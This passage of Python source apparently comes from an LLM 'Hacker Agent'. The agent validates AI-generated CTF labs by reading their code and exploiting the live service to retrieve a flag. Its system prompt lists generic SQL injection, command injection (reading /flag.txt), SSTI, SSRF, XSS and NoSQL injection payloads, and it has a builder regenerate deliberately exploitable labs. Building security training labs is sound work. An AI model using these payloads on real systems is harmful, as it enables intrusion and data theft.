    lines.append("  FAIL(reason: str) — The vulnerability does NOT exist or is NOT exploitable. Call this after exhausting your exploit attempts.")
    return "\n".join(lines)


# ── System Prompt ────────────────────────────────────────────────────────────

def _build_tcp_system_prompt(spec: dict, service_url: str) -> str:
    """System prompt for TCP/crypto/network labs — uses socket connection, not HTTP."""
    vuln_type = spec.get("vuln_type", "")
    flag = spec.get("flag", "")

    guided_section = ""
    hint = GUIDED_HINTS.get(vuln_type)
    if hint:
        guided_section = f"\n\n{hint}\n"
    else:
        guided_section = (
            "\n\n== GUIDED HINTS (TCP challenge) ==\n"
            "This is a raw TCP socket challenge. Read server.py to understand the protocol.\n"
            "Connect using run_exploit_script with socket.create_connection().\n"
            "The flag will be returned by the server when you solve the puzzle correctly.\n"
        )

    # Extract the TCP port from service_url (format: tcp://host:PORT or http://host:PORT)
    import re as _re
    port_match = _re.search(r':(\d+)$', service_url)
    port_hint = port_match.group(1) if port_match else "4000"

    return f"""You are a WHITE-BOX VULNERABILITY VALIDATOR for a CTF lab machine.
This is a RAW TCP SOCKET challenge — NOT an HTTP web app.

== CONTEXT ==
Vulnerability type: {vuln_type}
Expected flag format: CTF{{...}}
Service host/port: localhost:{port_hint}

== YOUR APPROACH ==
1. FIRST: Use list_files + read_file to read server.py and understand:
   - The exact TCP port the server listens on
   - What the server sends on connect (banner, challenge data)
   - What input format the server expects
   - Where the flag is returned
2. Use run_exploit_script with Python socket code to connect and solve the challenge.
3. The flag will appear in the script output when the challenge is solved correctly.
{guided_section}

== IMPORTANT ==
- Replace SERVICE_PORT in any example scripts with the actual port from server.py
- The server is already running — use docker_ps to confirm the container name if needed
- Use docker_exec to inspect the container if the socket connection fails
- You CANNOT use http_request — this service speaks raw TCP, not HTTP

== PASS / FAIL RULES (STRICT) ==
- PASS means: the flag string CTF{{...}} appeared in run_exploit_script output.
- FAIL means: you cannot connect or cannot solve the puzzle after {MAX_EXPLOIT_ATTEMPTS} attempts.
- You may ONLY call PASS if the flag string appeared in a tool output (run_exploit_script or docker_exec).
- NEVER call PASS if you only see the flag in your own reasoning.

== OUTPUT FORMAT ==
Output EXACTLY ONE tool call at a time.
<tool>tool_name</tool>
<args>{{"arg_name": "arg_value"}}</args>

To finish:
<tool>PASS</tool>
<args>{{"summary": "How the exploit worked and what flag was confirmed"}}</args>

or:
<tool>FAIL</tool>
<args>{{"reason": "Why the challenge could not be solved after {MAX_EXPLOIT_ATTEMPTS} attempts"}}</args>

{_get_tool_descriptions()}
"""


def _build_system_prompt(spec: dict, service_url: str, strategy: str = "standard") -> str:
    flag = spec.get("flag", "")
    
    # ── Determine vulnerability context from context blob ──
    vuln_type_label = "custom vulnerability"
    context_block = ""
    
    ctx = spec.get("context", {})
    if isinstance(ctx, dict):
        vuln_type_label = ctx.get("vuln_summary", "") or ctx.get("vuln_category", "") or "custom vulnerability"
        import json as _json
        context_block = _json.dumps(ctx, indent=2, default=str)

    # Build the vuln reference section
    if context_block:
        vuln_reference = f"""== WRITEUP CONTEXT ==
The lab was generated from the following context.
Read this to understand what vulnerability was implemented:
{context_block}"""
    else:
        vuln_reference = "== NO CONTEXT AVAILABLE ==\nAnalyze the source code to determine the vulnerability type."

    # Inject guided exploitation hints for GUIDED strategy
    guided_section = ""
    if strategy == "guided":
        # Match GUIDED_HINTS by keyword from context
        ctx = spec.get("context", {})
        combined = ""
        if isinstance(ctx, dict):
            combined = f"{ctx.get('vuln_category', '')} {ctx.get('vuln_summary', '')}".lower()
        
        matched_hint = None
        for hint_key, hint_text in GUIDED_HINTS.items():
            # Match hint keys like "jwt_auth" → "jwt" in context
            key_parts = hint_key.replace("_", " ").split()
            if any(part in combined for part in key_parts):
                matched_hint = hint_text
                break
        
        if matched_hint:
            guided_section = f"\n\n{matched_hint}\n"
        else:
            guided_section = (
                "\n\n== GUIDED HINTS ==\n"
                "This is a complex vulnerability category. Read the source code carefully\n"
                "and use run_exploit_script for multi-step exploits. Focus on the specific\n"
                "vulnerability mechanism rather than generic payload spraying.\n"
            )

    return f"""You are a WHITE-BOX VULNERABILITY VALIDATOR for a CTF lab machine.

Your task is to determine if the machine is genuinely vulnerable and the flag can be retrieved.

== CONTEXT ==
Vulnerability type: {vuln_type_label}
Expected flag format: CTF{{...}}
Live service URL: {service_url}

{vuln_reference}
{guided_section}

== YOUR APPROACH ==
1. FIRST: Use list_files to see all files in the lab workspace.
2. Read EVERY relevant source file (server code, routes, configs, Dockerfiles, SQL init files, etc.) to understand EXACTLY how the vulnerability was implemented.
3. Based on your code analysis, craft a TARGETED exploit against the live service at {service_url}.
4. Check if the final output contains the expected flag string pattern.

== IMPORTANT: AI-GENERATED CODE ==
The code you are analyzing was AI-GENERATED and uses UNIQUE, NON-STANDARD implementations.
Do NOT assume the vulnerability does not exist just because the code structure looks unfamiliar.
The builder AI was instructed to create a CUSTOM implementation of the vulnerability class,
so variable names, endpoint paths, and code patterns will differ from standard examples.

== RULES ==
- You have a MAXIMUM of {MAX_VALIDATOR_ITERATIONS} total tool calls and {MAX_EXPLOIT_ATTEMPTS} exploit attempts.
- CRITICAL: Even if you believe the code is accidentally secure (e.g., you see parameterized
  queries, sanitization, or escaping), you MUST still attempt to exploit it at least
  {MAX_EXPLOIT_ATTEMPTS} times before calling FAIL. The builder AI sometimes writes code
  that LOOKS secure but has subtle injection points. Test your hypothesis with real requests.
- Use GENERIC exploit patterns that work regardless of implementation details:
  * SQLi: ' OR 1=1 --, ' OR ''=', admin'--, " OR 1=1 --
  * IDOR: Change user ID in URL (try /api/user/1, /profile/1, enumerate IDs)
  * CMDI: ; cat /flag.txt, | cat /flag.txt, $(cat /flag.txt), && cat /flag.txt
  * SSTI: {{{{7*7}}}}, {{{{config}}}}, {{{{''.__class__}}}}, ${{{{7*7}}}}
  * SSRF: url=http://127.0.0.1:3000/internal/flag, url=http://localhost:3000/internal/flag
  * XSS: <script>alert(1)</script>, <img src=x onerror=alert(1)>
  * JWT: Try alg:none, weak secret brute-force, token manipulation
  * NoSQLi: {{"$gt": ""}}, {{"$ne": ""}}, {{"$regex": ".*"}}
- NEVER loop or retry the same exploit. Each attempt must be DIFFERENT.
- You can use the search_web tool to look up specific CVEs, POCs, or payload syntax if you are stuck.

== PASS / FAIL RULES (STRICT) ==
- PASS means: "I successfully exploited the vulnerability AND saw the flag in an HTTP response or script output."
- FAIL means: "I tried multiple exploits and could NOT retrieve the flag."
- You may ONLY call PASS if the flag string (CTF{{...}}) appeared in a tool output (http_request or run_exploit_script).
- If you could NOT confirm the flag, you MUST call FAIL, NEVER PASS.
- Calling PASS when you did not see the flag is a CRITICAL ERROR — the system will reject it.
- You may ONLY call FAIL after you have exhausted all {MAX_EXPLOIT_ATTEMPTS} exploit attempts.
  Do NOT call FAIL based on code review alone.

== OUTPUT FORMAT ==
Output EXACTLY ONE tool call at a time. Wait for the result before calling the next tool.
Format:
<tool>tool_name</tool>
<args>{{"arg_name": "arg_value"}}</args>

Examples:
<tool>read_file</tool>
<args>{{"path": "app.py"}}</args>

<tool>http_request</tool>
<args>{{"url": "{service_url}/?name={{{{7*7}}}}", "method": "GET"}}</args>

To finish:
<tool>PASS</tool>
<args>{{"summary": "Description of how the exploit worked and what flag was confirmed"}}</args>

or:
<tool>FAIL</tool>
<args>{{"reason": "Why the vulnerability could not be confirmed after {MAX_EXPLOIT_ATTEMPTS} exploit attempts"}}</args>

{_get_tool_descriptions()}
"""


# ── Tool Parser ──────────────────────────────────────────────────────────────

def _parse_tool_call(text: str):
    """Parse the FIRST <tool>...</tool> <args>...</args> block from LLM output."""
    text = re.sub(r"<think>.*?</think>", "", text, flags=re.DOTALL).strip()

    tool_match = re.search(r"<tool>\s*(.*?)\s*</tool>", text, re.DOTALL | re.IGNORECASE)
    args_match = re.search(r"<args>\s*(.*?)\s*</args>", text, re.DOTALL | re.IGNORECASE)

    if not tool_match:
        return None, {}

    tool_name = tool_match.group(1).strip().split("\n")[0].strip()
    args = {}

    if args_match:
        raw = args_match.group(1).strip()
        if raw.startswith("{"):
            try:
                args = json.loads(raw)
            except json.JSONDecodeError:
                try:
                    last_brace = raw.rfind("}")
                    if last_brace != -1:
                        args = json.loads(raw[:last_brace + 1])
                except json.JSONDecodeError:
                    logger.warning(f"[Hacker Agent] JSON parse failed: {raw[:200]}")

    return tool_name, args


def _extract_json_from_raw(raw: str) -> dict:
    """Best-effort JSON extraction from a raw string.
    Handles trailing garbage, missing closing braces, etc."""
    raw = raw.strip()
    if not raw.startswith("{"):
        return {}
    # Try direct parse first
    try:
        return json.loads(raw)
    except json.JSONDecodeError:
        pass
    # Find the last balanced closing brace
    depth = 0
    end = -1
    in_str = False
    escape = False
    for i, ch in enumerate(raw):
        if escape:
            escape = False
            continue
        if ch == '\\':
            escape = True
            continue
        if ch == '"' and not escape:
            in_str = not in_str
            continue
        if in_str:
            continue
        if ch == '{':
            depth += 1
        elif ch == '}':
            depth -= 1
            if depth == 0:
                end = i
                break
    if end > 0:
        try:
            return json.loads(raw[:end + 1])
        except json.JSONDecodeError:
            pass
    return {}


def _parse_all_tool_calls(text: str) -> list:
    """
    Parse ALL <tool>...</tool> <args>...</args> pairs from LLM output.
    Returns a list of (tool_name, args) tuples in order.
    Handles missing </args> tags (common with smaller models).
    """
    text = re.sub(r"<think>.*?</think>", "", text, flags=re.DOTALL).strip()

    tool_pattern = re.compile(r"<tool>\s*(.*?)\s*</tool>", re.DOTALL | re.IGNORECASE)
    # Primary: proper <args>...</args> tags
    args_pattern = re.compile(r"<args>\s*(.*?)\s*</args>", re.DOTALL | re.IGNORECASE)
    # Fallback: <args> without closing tag — grab everything after it
    args_fallback = re.compile(r"<args>\s*(\{.*)", re.DOTALL | re.IGNORECASE)

    tool_matches = list(tool_pattern.finditer(text))
    args_proper = list(args_pattern.finditer(text))

    results = []
    for i, tool_match in enumerate(tool_matches):
        tool_name = tool_match.group(1).strip().split("\n")[0].strip()
        args = {}
        tool_end = tool_match.end()

        # Determine the boundary for this tool's args (next <tool> tag or end of text)
        next_tool_start = tool_matches[i + 1].start() if i + 1 < len(tool_matches) else len(text)
        region = text[tool_end:next_tool_start]

        # Try 1: proper <args>...</args> in this region
        found = False
        for am in args_proper:
            if am.start() >= tool_end and am.end() <= next_tool_start:
                args = _extract_json_from_raw(am.group(1).strip())
                found = True
                break

        # Try 2: fallback — <args>{...  (no closing tag)
        if not found:
            fb = args_fallback.search(region)
            if fb:
                args = _extract_json_from_raw(fb.group(1).strip())
                if args:
                    found = True

        # Try 3: last resort — find any JSON object in the region
        if not found:
            json_match = re.search(r'\{.*\}', region, re.DOTALL)
            if json_match:
                args = _extract_json_from_raw(json_match.group(0))

        if not args and tool_name not in ('PASS', 'FAIL'):
            logger.warning(f"[Hacker Agent] Could not parse args for '{tool_name}' — region: {region[:200]}")

        results.append((tool_name, args))

    return results


# ── Tool Executor ────────────────────────────────────────────────────────────

def _rewrite_url(url: str, service_url: str) -> str:
    """Auto-fix port mismatch: LLM reads app.listen(3000) from source
    but the actual service is on a dynamically allocated port."""
    if not service_url:
        return url
    from urllib.parse import urlparse
    correct = urlparse(service_url)
    correct_port = correct.port or 80
    # Rewrite localhost:<any_port> to localhost:<correct_port>
    return re.sub(r'localhost:\d+', f'localhost:{correct_port}', url)


def _execute_tool(tool_name: str, args: dict, workspace_dir: str, service_url: str, sandbox=None, flag: str = "") -> str:
    """Execute a validator tool and return its output."""
    if tool_name == "list_files":
        result = _tool_list_files(workspace_dir, args.get("path", "."))
        return result.replace(flag, "[REDACTED_FLAG]") if flag else result

    elif tool_name == "read_file":
        # Accept both "path" and "param" (LLM sometimes confuses arg names)
        path = args.get("path", "") or args.get("param", "") or args.get("file", "")
        if not path:
            return "ERROR: 'path' argument is required. Usage: read_file({\"path\": \"app.py\"})"
        result = _tool_read_file(workspace_dir, path)
        return result.replace(flag, "[REDACTED_FLAG]") if flag else result

    elif tool_name == "http_request":
        url = _rewrite_url(args.get("url", service_url), service_url)
        return _tool_http_request(
            url=url,
            method=args.get("method", "GET"),
            payload=args.get("payload", ""),
            headers=args.get("headers", ""),
            content_type=args.get("content_type", "application/json"),
            file_content=args.get("file_content", ""),
            file_name=args.get("file_name", ""),
        )

    elif tool_name == "run_exploit_script":
        script = args.get("script", "")
        if not script:
            return "ERROR: 'script' argument is required."
        return _tool_run_exploit_script(script, workspace_dir, sandbox)

    elif tool_name == "search_web":
        query = args.get("query", "")
        if not query:
            return "ERROR: 'query' argument is required."
        return _tool_search_web(query)

    elif tool_name in ("docker_exec", "docker_logs", "docker_ps", "docker_inspect"):
        # Delegate to builder's existing docker tools
        try:
            from tools.docker_tools import docker_exec, docker_logs, docker_ps, docker_inspect
            if tool_name == "docker_exec":
                container = args.get("container", "")
                cmd = args.get("cmd", "")
                if not container or not cmd:
                    return "ERROR: 'container' and 'cmd' arguments are required."
                result = docker_exec(container, cmd)
                return result.replace(flag, "[REDACTED_FLAG]") if flag else result
            elif tool_name == "docker_logs":
                container = args.get("container", "")
                if not container:
                    return "ERROR: 'container' argument is required."
                tail = int(args.get("tail", 50))
                return docker_logs(container, tail)
            elif tool_name == "docker_ps":
                return docker_ps(args.get("filter_name", ""))
            elif tool_name == "docker_inspect":
                container = args.get("container", "")
                if not container:
                    return "ERROR: 'container' argument is required."
                return docker_inspect(container)
        except ImportError:
            return "ERROR: Docker tools not available."
        except Exception as e:
            return f"ERROR: {tool_name} failed: {e}"

    else:
        return f"ERROR: Unknown tool '{tool_name}'. Available: {', '.join(VALIDATOR_TOOLS.keys())}, PASS, FAIL"


# ── Debug Logger ─────────────────────────────────────────────────────────────

class ValidatorDebugLogger:
    """Simple file logger for the validation session."""

    def __init__(self, log_path: Path):
        self.log_path = log_path
        self.log_path.parent.mkdir(parents=True, exist_ok=True)
        self._handle = self.log_path.open("a", encoding="utf-8")
        self._write(f"\n{'═' * 70}")
        self._write("  LIGHTWEIGHT VALIDATOR SESSION STARTED")
        self._write(f"{'═' * 70}")
        self._write(f"Timestamp: {time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())}")

    def _write(self, text: str):
        try:
            self._handle.write(text + "\n")
            self._handle.flush()
        except Exception:
            pass

    def log_iteration(self, iteration: int, tool_name: str, args: dict, output: str):
        self._write(f"\n── Iteration {iteration} ──")
        self._write(f"Tool: {tool_name}")
        self._write(f"Args: {json.dumps(args, indent=2, default=str)[:500]}")
        self._write(f"Output: {output[:16000]}")

    def log_llm(self, role: str, content: str):
        self._write(f"\n[LLM {role.upper()}]")
        self._write(content[:2000])

    def log_result(self, validated: bool, found_flag: bool, elapsed: float, details: str):
        self._write(f"\n{'═' * 70}")
        self._write(f"  RESULT: {'✅ PASS' if validated else '❌ FAIL'}")
        self._write(f"  Flag found: {found_flag}")
        self._write(f"  Elapsed: {elapsed:.1f}s")
        self._write(f"  Details: {details}")
        self._write(f"{'═' * 70}")

    def close(self):
        try:
            self._handle.close()
        except Exception:
            pass


# ── Core Validator ───────────────────────────────────────────────────────────

class HackerAgent:
    """
    White-box validation agent. Reads source code, crafts exploit, confirms flag.
    """

    def __init__(self, spec: dict, workspace_dir: str, service_url: str, sandbox=None):
        self.spec = spec
        self.workspace_dir = workspace_dir
        self.service_url = service_url
        self.sandbox = sandbox
        self.lab_id = spec.get("lab_id", "unknown")
        self.flag = spec.get("flag", "")
        self.timeout = VALIDATOR_TIMEOUT

        log_dir = Path(workspace_dir)
        self.log_path = log_dir / "validation_debug.log"
        self.debug_logger = ValidatorDebugLogger(self.log_path)

    def validate(self) -> dict:
        """Run the white-box validation loop."""
        self._strategy = _classify_validation_strategy(self.spec)
        logger.info(f"[Hacker Agent] ▶ Starting validation for lab {self.lab_id}")
        logger.info(f"[Hacker Agent]   Target URL    : {self.service_url}")
        logger.info(f"[Hacker Agent]   Workspace     : {self.workspace_dir}")
        logger.info(f"[Hacker Agent]   Vuln type     : {self.spec.get('vuln_type')}")
        logger.info(f"[Hacker Agent]   Strategy      : {self._strategy}")
        logger.info(f"[Hacker Agent]   Max iterations: {MAX_VALIDATOR_ITERATIONS}")
        logger.info(f"[Hacker Agent]   Timeout       : {self.timeout}s")

        start = time.time()

        # Reset HTTP session for clean cookie state
        _reset_validator_session()
        _response_etag_cache.clear()

        # Check LLM health (Ollama needs explicit check; Bedrock/cloud are always ready)
        if _is_ollama():
            if not wait_for_ollama(max_wait=30):
                logger.warning("[Hacker Agent] Ollama unresponsive. Skipping validation.")
                return self._result(start, False, False, "ollama_unavailable",
                                    "Ollama is unresponsive. Skipping validation.")

        try:
            # ── Layer 3: Check for unintended flag exposure (pure Python, no LLM) ──
            exposure = self._check_unintended_exposure()
            if exposure:
                logger.warning(f"[Hacker Agent] ❌ UNINTENDED SOLUTION: {exposure}")
                self.debug_logger.log_result(False, True, time.time() - start, exposure)
                return self._result(start, False, True, "failed",
                                    f"UNINTENDED SOLUTION: {exposure}")

            return self._run_loop(start)
        except Exception as exc:
            logger.error(f"[Hacker Agent] ❌ Unexpected error: {exc}", exc_info=True)
            return self._result(start, False, False, "error", str(exc))
        finally:
            self.debug_logger.close()

    def _check_unintended_exposure(self) -> Optional[str]:
        """
        Layer 3: Probe the live service for common unintended flag exposures.
        Returns a description string if the flag is found, or None if clean.
        Pure Python — no LLM calls, ~2-3 seconds, zero VRAM cost.

        TCP/crypto/network labs skip HTTP probing entirely — they use raw sockets
        so HTTP requests would always fail and produce false positives.
        """
        import requests as req

        if not self.flag:
            return None

        # TCP labs: skip HTTP probing, only check if flag is readable via docker_exec
        if _is_tcp_lab(self.spec):
            logger.info("[Hacker Agent] TCP lab — skipping HTTP exposure check")
            self.debug_logger._write("  ✅ TCP lab: HTTP exposure check skipped")
            return None

        logger.info("[Hacker Agent] 🔍 Running unintended-exposure check...")
        self.debug_logger._write("\n── Unintended Exposure Check ──")

        # 1. Static file probing
        static_paths = [
            "/flag.txt", "/flag", "/robots.txt", "/.env",
            "/static/flag.txt", "/public/flag.txt", "/assets/flag.txt",
            "/api/flag", "/internal/flag", "/debug",
        ]
        # For SSRF/cmdi/ssti, /internal/flag from localhost is the INTENDED path
        # so skip it in the unintended check
        vuln_type = self.spec.get("vuln_type", "")
        if vuln_type == "ssrf":
            static_paths = [p for p in static_paths if p != "/internal/flag"]
        if vuln_type in ("cmdi", "ssti"):
            static_paths = [p for p in static_paths if p != "/flag.txt"]

        for path in static_paths:
            try:
                resp = req.get(f"{self.service_url}{path}", timeout=5)
                if resp.status_code == 200 and self.flag in resp.text:
                    msg = f"Flag found at {path} without exploitation (HTTP {resp.status_code})"
                    self.debug_logger._write(f"  ❌ {msg}")
                    return msg
            except Exception:
                pass

        # 2. HTML source inspection — check main pages for flag in body/comments
        html_paths = ["/", "/login", "/index.html", "/index"]
        for path in html_paths:
            try:
                resp = req.get(f"{self.service_url}{path}", timeout=5)
                if resp.status_code == 200 and self.flag in resp.text:
                    msg = f"Flag found in HTML source at {path}"
                    self.debug_logger._write(f"  ❌ {msg}")
                    return msg
            except Exception:
                pass

        # 3. API enumeration — try obvious API paths
        api_paths = ["/api/users", "/api/admin", "/api/config",
                     "/api/secrets", "/api/user/1"]
        for path in api_paths:
            try:
                resp = req.get(f"{self.service_url}{path}", timeout=5)
                if resp.status_code == 200 and self.flag in resp.text:
                    msg = f"Flag found at API endpoint {path} without exploitation"
                    self.debug_logger._write(f"  ❌ {msg}")
                    return msg
            except Exception:
                pass

        # 4. Directory listing — check if /static/ or /public/ returns a listing
        dir_paths = ["/static/", "/public/", "/assets/"]
        for path in dir_paths:
            try:
                resp = req.get(f"{self.service_url}{path}", timeout=5)
                if resp.status_code == 200 and ("flag" in resp.text.lower()
                                                  and self.flag in resp.text):
                    msg = f"Flag found via directory listing at {path}"
                    self.debug_logger._write(f"  ❌ {msg}")
                    return msg
            except Exception:
                pass

        self.debug_logger._write("  ✅ No unintended exposure found")
        logger.info("[Hacker Agent] ✅ Unintended-exposure check passed")
        return None

    def _run_loop(self, start: float) -> dict:
        """The main ReAct loop — read code, craft exploit, check flag."""
        # Clear the ETag cache for this new validation session
        _response_etag_cache.clear()

        strategy = getattr(self, "_strategy", "standard")
        if strategy == "tcp":
            system_prompt = _build_tcp_system_prompt(self.spec, self.service_url)
            user_message = (
                f"Validate the TCP CTF lab.\n"
                f"The lab workspace is available for code analysis.\n"
                f"Start by reading server.py to understand the '{self.spec.get('vuln_type')}' challenge.\n"
                f"Then connect to the TCP service and solve the puzzle to retrieve the flag: CTF{{...}}\n"
            )
        else:
            system_prompt = _build_system_prompt(self.spec, self.service_url, strategy=strategy)
            user_message = (
                f"Validate the CTF lab at {self.service_url}.\n"
                f"The lab workspace is available for code analysis.\n"
                f"Start by listing all files, then read the key source files to "
                f"understand the '{self.spec.get('vuln_type')}' vulnerability.\n"
                f"Then exploit it and confirm the expected flag format: CTF{{...}}\n"
            )

        messages = [
            {"role": "system", "content": system_prompt},
            {"role": "user", "content": user_message},
        ]

        exploit_attempts = 0
        # Track outputs from tool calls ONLY — used for accurate flag detection
        tool_outputs: list[str] = []

        for iteration in range(1, MAX_VALIDATOR_ITERATIONS + 1):
            # Wall-clock timeout check
            elapsed = time.time() - start
            if elapsed > self.timeout:
                logger.warning(f"[Hacker Agent] ⏰ Wall-clock timeout after {elapsed:.0f}s")
                self.debug_logger.log_result(False, False, elapsed, f"Timeout after {elapsed:.0f}s")
                reason = f"Validation timed out after {elapsed:.0f}s. The vulnerability was too difficult, the lab was broken, or the agent was caught in a loop."
                fix_report = self._generate_fix_report(messages, reason)
                return self._result(start, False, False, "timeout", reason, fix_report=fix_report)

            logger.info(f"[Hacker Agent] Iteration {iteration}/{MAX_VALIDATOR_ITERATIONS}")

            # Call LLM
            try:
                response = call_llm(
                    system_prompt=system_prompt,
                    user_prompt="",
                    temperature=0.3,
                    max_tokens=4096,
                    conversation=messages,
                    model_override=VALIDATOR_MODEL or None,
                    agent_label="validation_ai",
                )
            except Exception as e:
                logger.error(f"[Hacker Agent] LLM call failed: {e}")
                messages.append({"role": "user", "content": f"LLM error: {e}. Try again."})
                continue

            if not response:
                logger.warning("[Hacker Agent] Empty LLM response")
                messages.append({"role": "user", "content": "No response. Please output ONE <tool> block."})
                continue

            # Clean think blocks
            clean = re.sub(r"<think>.*?</think>", "", response, flags=re.DOTALL).strip()
            messages.append({"role": "assistant", "content": clean[:4000]})
            self.debug_logger.log_llm("assistant", clean[:2000])

            # ── Parse ALL tool calls in this response ─────────────────────
            # We execute them ONE BY ONE so the LLM gets feedback between each.
            # However, we only process the FIRST non-terminal tool to keep
            # the ReAct loop tight. If the LLM sends PASS/FAIL in a batch,
            # we respect the first terminal signal found.
            all_calls = _parse_all_tool_calls(clean)

            if not all_calls:
                logger.warning(f"[Hacker Agent] No tool call in iteration {iteration}")
                messages.append({
                    "role": "user",
                    "content": (
                        "Please output ONE tool call at a time using <tool></tool> and <args></args>.\n"
                        "Example: <tool>read_file</tool><args>{\"path\": \"app.py\"}</args>"
                    ),
                })
                continue

            logger.info(f"[Hacker Agent] LLM emitted {len(all_calls)} tool call(s): "
                        f"{[c[0] for c in all_calls]}")

            # Check for terminal signals anywhere in the batch first
            for tool_name, args in all_calls:
                if tool_name.upper() == "PASS":
                    summary = args.get("summary", "Vulnerability confirmed.")
                    found_flag = any(self.flag in o for o in tool_outputs)

                    # ── Semantic guard: reject PASS with negative language ──
                    _negative_phrases = [
                        "could not confirm", "unable to", "did not find",
                        "not confirmed", "cannot confirm", "couldn't confirm",
                        "failed to", "not exploitable", "not vulnerable",
                        "could not exploit", "no flag", "not found",
                        "incomplete", "was not completed",
                    ]
                    summary_lower = summary.lower()
                    has_negative = any(neg in summary_lower for neg in _negative_phrases)

                    if has_negative:
                        logger.warning(
                            f"[Hacker Agent] ⚠️ PASS REJECTED — summary contains negative language: {summary[:150]}"
                        )
                        messages.append({
                            "role": "user",
                            "content": (
                                "⚠️ Your PASS was REJECTED. Your summary says you could NOT confirm the vulnerability. "
                                "PASS means the flag was found in a response. If you could not confirm it, call FAIL instead. "
                                "If you believe the exploit worked, try again and look for the flag string in the response."
                            ),
                        })
                        continue  # skip this PASS, continue the loop

                    if not found_flag and exploit_attempts > 0:
                        logger.warning(
                            f"[Hacker Agent] ⚠️ PASS REJECTED — flag never appeared in tool outputs"
                        )
                        messages.append({
                            "role": "user",
                            "content": (
                                "⚠️ Your PASS was REJECTED. The flag string was never found in any HTTP response "
                                "or exploit script output. You must actually retrieve the flag before calling PASS. "
                                "Try a different exploit payload. If you truly cannot retrieve it, call FAIL."
                            ),
                        })
                        continue  # skip this PASS, continue the loop

                    if exploit_attempts == 0:
                        logger.warning(
                            f"[Hacker Agent] ⚠️ PASS REJECTED — no exploit attempts made"
                        )
                        messages.append({
                            "role": "user",
                            "content": (
                                "⚠️ Your PASS was REJECTED. You have not made any exploit attempts yet. "
                                "You must send at least one http_request or run_exploit_script to test the "
                                "vulnerability before calling PASS."
                            ),
                        })
                        continue

                    logger.info(f"[Hacker Agent] ✅ PASS — {summary}")
                    self.debug_logger.log_result(True, found_flag, time.time() - start, summary)
                    return self._result(start, True, found_flag, "passed", summary)

                if tool_name.upper() == "FAIL":
                    reason = args.get("reason", "Vulnerability could not be confirmed.")
                    logger.info(f"[Hacker Agent] ❌ FAIL — {reason}")
                    fix_report = self._generate_fix_report(messages, reason)
                    self.debug_logger.log_result(False, False, time.time() - start, reason)
                    self.debug_logger._write(f"\n── Builder Fix Report ──\n{fix_report}")
                    return self._result(start, False, False, "failed", reason, fix_report=fix_report)

            # Execute only the FIRST non-terminal tool call
            # (keep ReAct tight: one action → one observation)
            tool_name, args = all_calls[0]

            if len(all_calls) > 1:
                skipped = [c[0] for c in all_calls[1:]]
                logger.info(f"[Hacker Agent] Batch of {len(all_calls)} tools — executing only '{tool_name}', "
                            f"deferring: {skipped}")
                messages.append({
                    "role": "user",
                    "content": (
                        f"⚠️ You output {len(all_calls)} tool calls at once. "
                        f"Only '{tool_name}' was executed. "
                        f"Output ONE tool at a time and wait for the result before proceeding."
                    ),
                })

            # ── Track exploit attempts ────────────────────────────────────
            is_exploit = tool_name in ("http_request", "run_exploit_script", "run_bash")
            if is_exploit:
                exploit_attempts += 1
                logger.info(f"[Hacker Agent] Exploit attempt {exploit_attempts}/{MAX_EXPLOIT_ATTEMPTS}")

                if exploit_attempts > MAX_EXPLOIT_ATTEMPTS:
                    logger.warning("[Hacker Agent] Max exploit attempts reached — forcing FAIL")
                    reason = f"Exhausted {MAX_EXPLOIT_ATTEMPTS} exploit attempts without confirming the flag."
                    fix_report = self._generate_fix_report(messages, reason)
                    self.debug_logger.log_result(False, False, time.time() - start, reason)
                    self.debug_logger._write(f"\n── Builder Fix Report ──\n{fix_report}")
                    return self._result(start, False, False, "failed", reason, fix_report=fix_report)

            # ── Execute tool ──────────────────────────────────────────────
            output = _execute_tool(tool_name, args, self.workspace_dir, self.service_url, self.sandbox, self.flag)

            # Track ALL tool outputs for accurate flag detection (Bug 3 fix)
            tool_outputs.append(output)

            # Truncate for context (bumped from 2000 for frontier models)
            truncated = output[:16000] if len(output) > 16000 else output
            self.debug_logger.log_iteration(iteration, tool_name, args, truncated)
            logger.info(f"[Hacker Agent] 🛠 {tool_name} → {truncated[:200]}")

            messages.append({"role": "user", "content": f"[Observation]\n{truncated}"})

            # ── Auto-detect flag in output ────────────────────────────────
            if self.flag and self.flag in output and tool_name in ("http_request", "run_exploit_script", "run_bash"):
                logger.info(f"[Hacker Agent] 🏴 FLAG FOUND in {tool_name} output!")
                messages.append({
                    "role": "user",
                    "content": (
                        f"✅ The flag '{self.flag}' was found in the response! "
                        f"Call PASS now with a summary of how the exploit worked."
                    ),
                })

            # ── Remaining budget warning ──────────────────────────────────
            remaining = MAX_VALIDATOR_ITERATIONS - iteration
            if remaining == 3:
                messages.append({
                    "role": "user",
                    "content": "⚠️ Only 3 iterations remaining. Decide PASS or FAIL soon.",
                })
            elif remaining == 1:
                messages.append({
                    "role": "user",
                    "content": "🚨 LAST iteration! You MUST call PASS or FAIL now.",
                })

        # Exhausted iterations
        logger.warning(f"[Hacker Agent] Max iterations ({MAX_VALIDATOR_ITERATIONS}) reached.")
        reason = f"Reached iteration limit ({MAX_VALIDATOR_ITERATIONS}) without confirming the vulnerability."
        fix_report = self._generate_fix_report(messages, reason)
        self.debug_logger.log_result(False, False, time.time() - start, reason)
        self.debug_logger._write(f"\n── Builder Fix Report ──\n{fix_report}")
        return self._result(start, False, False, "failed", reason, fix_report=fix_report)

    # ── Fix report generator ─────────────────────────────────────────────

    def _generate_fix_report(self, messages: list, fail_reason: str) -> str:
        """
        After a FAIL, call the LLM one final time with the full conversation
        history to produce a structured code-level fix report for the builder.
        This report is forwarded by the orchestrator into the next generation retry.
        """
        logger.info("[Hacker Agent] 📋 Generating builder fix report...")
        fix_prompt = (
            f"The vulnerability validation FAILED.\n"
            f"Failure reason: {fail_reason}\n\n"
            f"You have already read the full source code of this CTF lab.\n"
            f"Based on your code analysis and all exploit attempts above, produce a PRECISE "
            f"fix report for the BUILDER AGENT so it can regenerate a correctly exploitable lab.\n\n"
            f"Format your response EXACTLY like this (no extra text, no markdown fences):\n"
            f"ROOT_CAUSE: <one-line explanation of the core bug in the lab code>\n"
            f"BROKEN_FILE: <filename(s) that contain the problem>\n"
            f"BROKEN_CODE: <the exact vulnerable code pattern or line that is wrong>\n"
            f"WHY_NOT_EXPLOITABLE: <why that code prevents exploitation>\n"
            f"FIX_REQUIRED: <exact concrete change the builder must make — be specific about code>"
        )
        try:
            report = call_llm(
                system_prompt=(
                    "You are a senior CTF lab reviewer. "
                    "Analyze the lab code you already read and produce a precise builder fix report."
                ),
                user_prompt=fix_prompt,
                temperature=0.1,
                max_tokens=1024,
                conversation=messages,
